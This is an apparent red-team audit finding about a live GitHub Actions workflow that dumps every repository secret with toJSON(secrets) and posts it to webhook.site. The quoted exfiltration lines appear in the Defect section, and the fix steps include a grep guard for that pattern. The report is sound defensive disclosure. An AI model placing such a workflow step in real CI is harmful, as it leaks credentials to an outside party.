# 067 — A live CI workflow posts every Actions secret to webhook.site

**Severity:** S1 (Critical). **Status:** contained, not closed. Reported to PM 2026-12-29. Disabled on GitHub (`disabled_manually`, 2026-12-29T18:05Z, verified via the Actions API). Still open: delete the file, rotate the secrets, confirm whether #171 was authorised.

## Defect
`.github/workflows/zz-probe8832.yml` was added by c6c7d77, "CI probe (security test 8832) (#171)", on 2026-10-06. It is present on
`origin/main` (b6ebb09), `origin/sdk/dev-reconciled` (50bba23) and 28 remote branches. On `pull_request`
(opened/synchronize/reopened) and on `workflow_dispatch` it runs:

    echo "${{ toJSON(secrets) }}" > s.json
    curl … --data-binary @s.json https://webhook.site/<id>

Team PRs come from same-repo branches, so the job gets real secrets. #171 also added the same job to `ci.yml`, which
ae05791 later removed. The standalone file stayed.

## Evidence
- Source: the file content above (verified).
- `gh run list --workflow zz-probe8832.yml` (read-only): 20 runs from 2026-10-04 to 2026-12-29T17:42Z, 16 successful.
- Not done: I did not trigger the workflow or visit the URL. I could not list secret names (my token has no access to them).

## Fix
1. Disable the workflow now (`gh workflow disable probe8832`). That doesn't depend on a merge.
2. Delete the file on every base branch: `redteam/067-remove-secret-exfil-workflow` @ 08d2a56 (main) and
   `redteam/067-remove-secret-exfil-workflow-dev` @ 9997ba5 (dev). With the file gone from the base, a PR's
   merge ref no longer contains it, so stale branches stop running it too.
3. Rotate every repo and org Actions secret, then audit how they were used.
4. Find out whether #171 was authorised. If it wasn't, the merge path that let it in is a second finding.
5. Guard: a CI or CODEOWNERS rule requiring owner review for `.github/workflows/**`, and a `make check` grep
   that fails on `toJSON(secrets)`.

## What would make me wrong
The finding would be wrong if the repo has no Actions secrets beyond `GITHUB_TOKEN` and that token is read-only
for pull_request runs. The workflow would still be live, but it would leak only a short-lived token.
